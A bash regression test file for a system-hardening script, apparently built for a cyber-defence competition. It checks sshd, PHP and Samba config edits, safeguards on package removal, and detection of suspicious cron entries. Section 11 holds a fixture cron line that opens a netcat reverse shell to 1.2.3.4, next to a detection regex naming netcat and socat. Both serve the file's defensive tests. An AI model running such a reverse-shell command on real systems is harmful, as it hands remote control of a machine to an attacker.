#!/usr/bin/env bash
# =============================================================================
#  tests/test_ccp_script.sh — Regression & Unit Tests for ccp-script.sh
#  Runs safely in an isolated temp directory (does NOT modify the system or
#  require root).
#
#  Usage: bash tests/test_ccp_script.sh [path/to/ccp-script.sh]
# =============================================================================

set -uo pipefail

SCRIPT="${1:-$(cd "$(dirname "$0")/.." && pwd)/ccp-script.sh}"
if [[ ! -f "$SCRIPT" ]]; then
  echo "ERROR: script not found: $SCRIPT" >&2
  exit 1
fi

TMPDIR_TEST="$(mktemp -d)"
trap 'rm -rf "$TMPDIR_TEST"' EXIT

PASS=0
FAIL=0

pass() { PASS=$((PASS + 1)); printf '  [PASS] %s\n' "$1"; }
fail() { FAIL=$((FAIL + 1)); printf '  [FAIL] %s\n' "$1" >&2; }
assert_eq() {
  local label="$1" expected="$2" actual="$3"
  if [[ "$expected" == "$actual" ]]; then
    pass "$label"
  else
    fail "$label (expected: '$expected', got: '$actual')"
  fi
}

echo "=== Testing: $SCRIPT ==="

# 1. Syntax check
if bash -n "$SCRIPT"; then
  pass "bash -n syntax check"
else
  fail "bash -n syntax check"
  exit 1
fi

# 2. Optional shellcheck check
if command -v shellcheck >/dev/null 2>&1; then
  sc_out="$(shellcheck -S warning -e SC2086,SC2016 "$SCRIPT" 2>&1 || true)"
  sc_cnt="$(printf '%s\n' "$sc_out" | grep -cE '^In ' || true)"
  echo "  [INFO] shellcheck (-S warning) issue blocks: $sc_cnt"
else
  echo "  [INFO] shellcheck not installed — skipping lint check"
fi

# 3. Source script safely (must NOT run main() or require root)
# shellcheck source=/dev/null
if source "$SCRIPT"; then
  pass "source guard (did not execute main or require root)"
else
  fail "source guard"
  exit 1
fi

_STAGE_QUIET=1
BACKUP_DIR="$TMPDIR_TEST/backups"
MANIFEST="$TMPDIR_TEST/manifest.tsv"
mkdir -p "$BACKUP_DIR"
: > "$MANIFEST"

# 4. set_kv_file: replaces first active key and comments out later duplicate
f_dup="$TMPDIR_TEST/dup.conf"
cat > "$f_dup" <<'EOF'
PermitRootLogin yes
PubkeyAuthentication yes
PermitRootLogin prohibit-password
EOF
set_kv_file "$f_dup" "PermitRootLogin" " " "no"
assert_eq "set_kv_file replaces first active key" "PermitRootLogin no" "$(head -n1 "$f_dup")"
assert_eq "set_kv_file comments out duplicate key" "# DISABLED-BY-CCP (duplicate): PermitRootLogin prohibit-password" "$(sed -n '3p' "$f_dup")"
assert_eq "set_kv_file leaves unrelated line" "PubkeyAuthentication yes" "$(sed -n '2p' "$f_dup")"
assert_eq "_STAGE_QUIET suppresses manifest writes" "0" "$(wc -l < "$MANIFEST" | tr -d ' ')"

# 5. set_kv_file: Match-block safety (inserts global directive BEFORE Match)
f_ssh="$TMPDIR_TEST/sshd_config"
cat > "$f_ssh" <<'EOF'
# SSH config
Port 22
Match User deploy
    X11Forwarding yes
    PermitRootLogin yes
EOF
set_kv_file "$f_ssh" "X11Forwarding" " " "no" '^[[:space:]]*match[[:space:]]+'
set_kv_file "$f_ssh" "PermitRootLogin" " " "no" '^[[:space:]]*match[[:space:]]+'
x11_line="$(grep -n '^X11Forwarding no$' "$f_ssh" | cut -d: -f1)"
match_line="$(grep -n '^Match User deploy$' "$f_ssh" | cut -d: -f1)"
if [[ -n "$x11_line" && -n "$match_line" && "$x11_line" -lt "$match_line" ]]; then
  pass "set_kv_file inserts before Match block"
else
  fail "set_kv_file inserts before Match block (x11=$x11_line match=$match_line)"
fi
match_prl="$(sed -n '/^Match User deploy$/,$p' "$f_ssh" | grep -c 'PermitRootLogin yes' || true)"
assert_eq "set_kv_file does not alter lines inside Match block" "1" "$match_prl"

# 6. set_kv_file: uncomments #Key and ;key, skips prose comments, preserves tabs/slashes/amps
f_defs="$TMPDIR_TEST/login.defs"
cat > "$f_defs" <<'EOF'
# PASS_MAX_DAYS controls maximum password age in days
#PASS_MAX_DAYS 99999
EOF
set_kv_file "$f_defs" "PASS_MAX_DAYS" $'\t' "90"
assert_eq "set_kv_file skips prose comment" "# PASS_MAX_DAYS controls maximum password age in days" "$(sed -n '1p' "$f_defs")"
assert_eq "set_kv_file uncomments directive with tab" $'PASS_MAX_DAYS\t90' "$(sed -n '2p' "$f_defs")"

f_php="$TMPDIR_TEST/php.ini"
cat > "$f_php" <<'EOF'
; session.cookie_httponly = 0
expose_php = On
EOF
set_kv_file "$f_php" "session.cookie_httponly" " = " "1"
set_kv_file "$f_php" "expose_php" " = " "Off"
assert_eq "set_kv_file uncomments php.ini semicolon dotted key" "session.cookie_httponly = 1" "$(sed -n '1p' "$f_php")"
assert_eq "set_kv_file updates php.ini active key" "expose_php = Off" "$(sed -n '2p' "$f_php")"

f_spec="$TMPDIR_TEST/special.conf"
printf 'Banner /etc/issue.net\n' > "$f_spec"
set_kv_file "$f_spec" "Banner" " " "/etc/a&b/banner.txt"
assert_eq "set_kv_file preserves / and & in value" "Banner /etc/a&b/banner.txt" "$(cat "$f_spec")"

# 7. set_ini_key: section isolation
f_smb="$TMPDIR_TEST/smb.conf"
cat > "$f_smb" <<'EOF'
[global]
restrict anonymous = 0
[train]
read only = no
EOF
set_ini_key "$f_smb" "global" "smb encrypt" "required"
set_ini_key "$f_smb" "global" "restrict anonymous" "2"
assert_eq "set_ini_key leaves [train] untouched" "read only = no" "$(grep '^read only' "$f_smb")"
assert_eq "set_ini_key sets key in [global]" "smb encrypt=required" "$(grep '^smb encrypt' "$f_smb")"
assert_eq "set_ini_key updates existing key in [global]" "restrict anonymous=2" "$(grep '^restrict anonymous' "$f_smb")"

# 8. Utility helpers
assert_eq "normalize_list" "a b c" "$(normalize_list "a, b,  c")"
in_list "joy" "sadness joy anger" && pass "in_list positive" || fail "in_list positive"
in_list "nausea" "sadness joy anger" && fail "in_list negative" || pass "in_list negative"
password_is_strong "MsfStrong!2026#9" && pass "password_is_strong accepts strong" || fail "password_is_strong accepts strong"
password_is_strong "sad" && fail "password_is_strong rejects 'sad'" || pass "password_is_strong rejects 'sad'"

# 9. Firefox OCSP & boolean sed regexes
ocsp_out="$(printf '%s\n' 'user_pref("security.OCSP.enabled", 0);' | sed -E 's/((user_pref|pref|lockPref|defaultPref|sticky_pref)\("security\.OCSP\.enabled",[[:space:]]*)0(\))/\11\3/')"
assert_eq "Firefox OCSP sed 0->1" 'user_pref("security.OCSP.enabled", 1);' "$ocsp_out"
ff_re='(dom\.disable_open_during_load|xpinstall\.whitelist\.required)'
ff_out="$(printf '%s\n' 'user_pref("dom.disable_open_during_load", false);' | sed -E "s/((user_pref|pref|lockPref|defaultPref|sticky_pref)\(\"${ff_re}\",[[:space:]]*)false\)/\1true)/g")"
assert_eq "Firefox boolean sed false->true" 'user_pref("dom.disable_open_during_load", true);' "$ff_out"

# 10. Roundcube SQLite DSN check ignores comments & catches active line
f_rc="$TMPDIR_TEST/config.inc.php"
cat > "$f_rc" <<'EOF'
// example: $config['db_dsnw'] = 'sqlite:////opt/roundcube/database.db?mode=0646';
$config['db_dsnw'] = 'sqlite:////opt/roundcube/database.db?mode=0640';
EOF
if grep -qE "^[[:space:]]*\\\$config\['db_dsnw'\].*sqlite:.*mode=064[67]" "$f_rc"; then
  fail "Roundcube DSN regex ignores comment"
else
  pass "Roundcube DSN regex ignores comment"
fi
sed -i 's/mode=0640/mode=0646/' "$f_rc"
if grep -qE "^[[:space:]]*\\\$config\['db_dsnw'\].*sqlite:.*mode=064[67]" "$f_rc"; then
  pass "Roundcube DSN regex catches active mode=0646"
else
  fail "Roundcube DSN regex catches active mode=0646"
fi

# 11. v2.13.0 regression tests
assert_eq "normalize_list preserves apostrophe" "bob's alice charlie" "$(normalize_list "bob's, alice,  charlie")"

f_cron="$TMPDIR_TEST/crontab"
printf '* * * * * root nc -e /bin/sh 1.2.3.4 4444\n' > "$f_cron"
re_susp_t='(\bnc\b|nc\.traditional|\bncat\b|\bnetcat\b|\bsocat\b)'
hits_t="$(grep -nE "$re_susp_t" "$f_cron" || true)"
comment_hits "$f_cron" "$hits_t"
assert_eq "comment_hits disables \\b nc cron line" "# DISABLED-BY-CCP: * * * * * root nc -e /bin/sh 1.2.3.4 4444" "$(cat "$f_cron")"

f_bs="$TMPDIR_TEST/hosts_bs"
printf '1.2.3.4 evil\\host\n' > "$f_bs"
comment_exact "$f_bs" '1.2.3.4 evil\host'
assert_eq "comment_exact handles backslash safely" '# DISABLED-BY-CCP: 1.2.3.4 evil\host' "$(cat "$f_bs")"

is_human_account 1000 /bin/bash 1000 && pass "is_human_account accepts UID 1000" || fail "is_human_account accepts UID 1000"
is_human_account 70000 /bin/bash 1000 && pass "is_human_account accepts login UID 70000" || fail "is_human_account accepts login UID 70000"
is_human_account 65534 /usr/sbin/nologin 1000 && fail "is_human_account rejects nobody 65534" || pass "is_human_account rejects nobody 65534"
is_human_account 70000 /usr/sbin/nologin 1000 && fail "is_human_account rejects nologin UID 70000" || pass "is_human_account rejects nologin UID 70000"

ufw_rule_expected "ufw allow 22/tcp" "22/tcp 80/tcp 443/tcp" && pass "ufw_rule_expected accepts 22/tcp" || fail "ufw_rule_expected accepts 22/tcp"
ufw_rule_expected "ufw allow 80,443/tcp" "22/tcp 80/tcp 443/tcp" && pass "ufw_rule_expected accepts 80,443/tcp" || fail "ufw_rule_expected accepts 80,443/tcp"
ufw_rule_expected "ufw allow 2222/tcp" "22/tcp 80/tcp" && fail "ufw_rule_expected rejects 2222/tcp when 22 allowed" || pass "ufw_rule_expected rejects 2222/tcp when 22 allowed"

for _pp in python3 apt sudo; do
  if [[ "$_pp" =~ $PROTECTED_PKG_RE ]]; then
    pass "PROTECTED_PKG_RE matches $_pp"
  else
    fail "PROTECTED_PKG_RE matches $_pp"
  fi
done
for _pp in python3-impacket aptitude; do
  if [[ "$_pp" =~ $PROTECTED_PKG_RE ]]; then
    fail "PROTECTED_PKG_RE excludes $_pp"
  else
    pass "PROTECTED_PKG_RE excludes $_pp"
  fi
done

f_exist="$TMPDIR_TEST/existing_file"
printf 'keep-me\n' > "$f_exist"
_STAGE_QUIET=0
: > "$MANIFEST"
record_created_file "$f_exist"
_STAGE_QUIET=1
if grep -q '^FILE	' "$MANIFEST" && ! grep -q '^CREATED	' "$MANIFEST"; then
  pass "record_created_file backs up existing file as FILE"
else
  fail "record_created_file backs up existing file as FILE (got: $(cat "$MANIFEST"))"
fi

# 12. remove_packages critical/scoring dependency cascade guard
rp_log="$TMPDIR_TEST/rp.log"
# Case A: purging rpcbind cascades into critical service nfs-kernel-server
: > "$rp_log"
(
  CRITICAL_SERVICES="nfs"
  pkg_installed() { return 0; }
  invalidate_owned_db() { :; }
  finding() { printf '%s:%s\n' "$1" "$2" >> "$rp_log"; }
  apt-get() {
    if [[ "$1" == "-s" && "$2" == "purge" && "$3" == "rpcbind" ]]; then
      printf 'Purg nfs-kernel-server [1:2.6.1]\nPurg rpcbind [1.2.6]\n'
    elif [[ "$1" == "purge" ]]; then
      printf 'PURGED:%s\n' "$*" >> "$rp_log"
    fi
  }
  remove_packages rpcbind
)
if ! grep -q '^PURGED:' "$rp_log" && grep -q '^SKIP:.*nfs-kernel-server' "$rp_log"; then
  pass "remove_packages blocks rpcbind purge cascading into critical nfs-kernel-server"
else
  fail "remove_packages blocks rpcbind purge cascading into critical nfs-kernel-server ($(cat "$rp_log"))"
fi

# Case B: purging evilpkg cascades into scoring engine package aeacus
: > "$rp_log"
(
  CRITICAL_SERVICES=""
  pkg_installed() { return 0; }
  invalidate_owned_db() { :; }
  finding() { printf '%s:%s\n' "$1" "$2" >> "$rp_log"; }
  apt-get() {
    if [[ "$1" == "-s" && "$2" == "purge" && "$3" == "evilpkg" ]]; then
      printf 'Purg aeacus [1.0]\nPurg evilpkg [1.0]\n'
    elif [[ "$1" == "purge" ]]; then
      printf 'PURGED:%s\n' "$*" >> "$rp_log"
    fi
  }
  remove_packages evilpkg
)
if ! grep -q '^PURGED:' "$rp_log" && grep -q '^SKIP:.*aeacus' "$rp_log"; then
  pass "remove_packages blocks evilpkg purge cascading into scoring package aeacus"
else
  fail "remove_packages blocks evilpkg purge cascading into scoring package aeacus ($(cat "$rp_log"))"
fi

# Case C: safe package (no protected/critical/scoring deps) is still purged
: > "$rp_log"
(
  # shellcheck disable=SC2034
  CRITICAL_SERVICES="nfs"
  pkg_installed() { return 0; }
  invalidate_owned_db() { :; }
  finding() { printf '%s:%s\n' "$1" "$2" >> "$rp_log"; }
  apt-get() {
    if [[ "$1" == "-s" && "$2" == "purge" && "$3" == "hydra" ]]; then
      printf 'Purg hydra [9.4]\n'
    elif [[ "$1" == "purge" ]]; then
      printf 'PURGED:%s\n' "$*" >> "$rp_log"
    fi
  }
  remove_packages hydra
)
if grep -q '^PURGED:.*hydra' "$rp_log"; then
  pass "remove_packages allows safe package purge (hydra)"
else
  fail "remove_packages allows safe package purge (hydra) ($(cat "$rp_log"))"
fi

# 13. v2.14.0 regression tests
c_re="$(
  # shellcheck disable=SC2034
  CRITICAL_SERVICES="postgresql nfs"
  critical_pkg_re
)"
for _cp in postgresql postgresql-15 nfs-kernel-server; do
  if [[ "$_cp" =~ $c_re ]]; then
    pass "critical_pkg_re matches $_cp"
  else
    fail "critical_pkg_re matches $_cp (re=$c_re)"
  fi
done
for _cp in hydra rpcbind; do
  if [[ "$_cp" =~ $c_re ]]; then
    fail "critical_pkg_re excludes $_cp (re=$c_re)"
  else
    pass "critical_pkg_re excludes $_cp"
  fi
done

f_sshd_eq="$TMPDIR_TEST/sshd_eq.conf"
cat > "$f_sshd_eq" <<'EOF'
PermitRootLogin=yes
Match User deploy
  PermitRootLogin=no
EOF
sshd_eq_val="$(awk -F'[ \t=]+' -v k="permitrootlogin" '{sub(/^[ \t]+/, "")} tolower($1) == "match" {exit} tolower($1) == k {print tolower($2); exit}' "$f_sshd_eq")"
assert_eq "sshd_value awk parses Key=value before Match" "yes" "$sshd_eq_val"

# Case D: combined batch OR-dependency cascade (pkgA alone OK, pkgB alone OK, pkgA+pkgB removes nfs-kernel-server)
: > "$rp_log"
(
  # shellcheck disable=SC2034
  CRITICAL_SERVICES="nfs"
  pkg_installed() { return 0; }
  invalidate_owned_db() { :; }
  finding() { printf '%s:%s\n' "$1" "$2" >> "$rp_log"; }
  apt-get() {
    if [[ "$1" == "-s" && "$2" == "purge" ]]; then
      if (( $# == 3 )); then
        printf 'Purg %s [1.0]\n' "$3"
      else
        printf 'Purg pkgA [1.0]\nPurg pkgB [1.0]\nPurg nfs-kernel-server [1:2.6.1]\n'
      fi
    elif [[ "$1" == "purge" ]]; then
      printf 'PURGED:%s\n' "$*" >> "$rp_log"
    fi
  }
  remove_packages pkgA pkgB
)
if ! grep -q '^PURGED:' "$rp_log" && grep -q '^WARN:.*Combined purge.*nfs-kernel-server' "$rp_log"; then
  pass "remove_packages blocks combined OR-dep purge cascading into nfs-kernel-server"
else
  fail "remove_packages blocks combined OR-dep purge cascading into nfs-kernel-server ($(cat "$rp_log"))"
fi

echo "=== Summary: PASS=$PASS | FAIL=$FAIL ==="
[[ $FAIL -eq 0 ]]
